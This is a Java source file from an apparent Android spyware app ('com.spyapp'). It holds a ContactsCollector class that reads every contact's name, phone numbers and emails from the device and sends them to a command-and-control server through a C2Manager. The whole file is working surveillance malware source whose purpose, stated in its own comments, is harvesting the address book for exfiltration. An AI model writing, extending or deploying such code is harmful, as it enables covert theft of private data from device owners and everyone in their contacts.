package com.spyapp.collector;

import android.Manifest;
import android.content.Context;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.provider.ContactsContract;
import android.util.Log;
import androidx.core.app.ActivityCompat;
import com.spyapp.crypto.C2Manager;
import org.json.JSONArray;
import org.json.JSONObject;

/**
 * Contacts Collector
 * Harvests complete address book with names, phone numbers, emails
 */
public class ContactsCollector {
    
    private static final String TAG = "ContactsCollector";
    private final Context context;
    private final C2Manager c2Manager;
    
    public ContactsCollector(Context context, C2Manager c2Manager) {
        this.context = context;
        this.c2Manager = c2Manager;
    }
    
    /**
     * Collects all contacts from device
     */
    public void collect() {
        if (!checkPermissions()) {
            Log.w(TAG, "Contacts permissions not granted");
            return;
        }
        
        try {
            JSONArray contactsArray = new JSONArray();
            
            Cursor cursor = context.getContentResolver().query(
                ContactsContract.Contacts.CONTENT_URI,
                null,
                null,
                null,
                ContactsContract.Contacts.DISPLAY_NAME + " ASC"
            );
            
            if (cursor != null && cursor.moveToFirst()) {
                do {
                    String contactId = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.Contacts._ID));
                    String name = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.Contacts.DISPLAY_NAME));
                    
                    JSONObject contact = new JSONObject();
                    contact.put("id", contactId);
                    contact.put("name", name);
                    
                    // Get phone numbers
                    JSONArray phonesArray = getPhoneNumbers(contactId);
                    if (phonesArray.length() > 0) {
                        contact.put("phones", phonesArray);
                    }
                    
                    // Get emails
                    JSONArray emailsArray = getEmails(contactId);
                    if (emailsArray.length() > 0) {
                        contact.put("emails", emailsArray);
                    }
                    
                    contactsArray.put(contact);
                    
                } while (cursor.moveToNext());
                
                cursor.close();
            }
            
            JSONObject json = new JSONObject();
            json.put("contacts", contactsArray);
            json.put("count", contactsArray.length());
            
            c2Manager.sendTelemetry("contacts", json);
            Log.d(TAG, "Contacts transmitted: " + contactsArray.length());
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to collect contacts", e);
        }
    }
    
    private JSONArray getPhoneNumbers(String contactId) {
        JSONArray phones = new JSONArray();
        
        try {
            Cursor cursor = context.getContentResolver().query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                null,
                ContactsContract.CommonDataKinds.Phone.CONTACT_ID + " = ?",
                new String[]{contactId},
                null
            );
            
            if (cursor != null && cursor.moveToFirst()) {
                do {
                    String phoneNumber = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER));
                    int type = cursor.getInt(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.TYPE));
                    
                    JSONObject phone = new JSONObject();
                    phone.put("number", phoneNumber);
                    phone.put("type", getPhoneType(type));
                    phones.put(phone);
                    
                } while (cursor.moveToNext());
                
                cursor.close();
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to get phone numbers for contact: " + contactId, e);
        }
        
        return phones;
    }
    
    private JSONArray getEmails(String contactId) {
        JSONArray emails = new JSONArray();
        
        try {
            Cursor cursor = context.getContentResolver().query(
                ContactsContract.CommonDataKinds.Email.CONTENT_URI,
                null,
                ContactsContract.CommonDataKinds.Email.CONTACT_ID + " = ?",
                new String[]{contactId},
                null
            );
            
            if (cursor != null && cursor.moveToFirst()) {
                do {
                    String email = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Email.ADDRESS));
                    emails.put(email);
                } while (cursor.moveToNext());
                
                cursor.close();
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to get emails for contact: " + contactId, e);
        }
        
        return emails;
    }
    
    private String getPhoneType(int type) {
        switch (type) {
            case ContactsContract.CommonDataKinds.Phone.TYPE_MOBILE: return "MOBILE";
            case ContactsContract.CommonDataKinds.Phone.TYPE_HOME: return "HOME";
            case ContactsContract.CommonDataKinds.Phone.TYPE_WORK: return "WORK";
            case ContactsContract.CommonDataKinds.Phone.TYPE_FAX_WORK: return "FAX_WORK";
            case ContactsContract.CommonDataKinds.Phone.TYPE_FAX_HOME: return "FAX_HOME";
            case ContactsContract.CommonDataKinds.Phone.TYPE_PAGER: return "PAGER";
            case ContactsContract.CommonDataKinds.Phone.TYPE_OTHER: return "OTHER";
            default: return "CUSTOM";
        }
    }
    
    private boolean checkPermissions() {
        return ActivityCompat.checkSelfPermission(context, Manifest.permission.READ_CONTACTS) 
               == PackageManager.PERMISSION_GRANTED;
    }
}
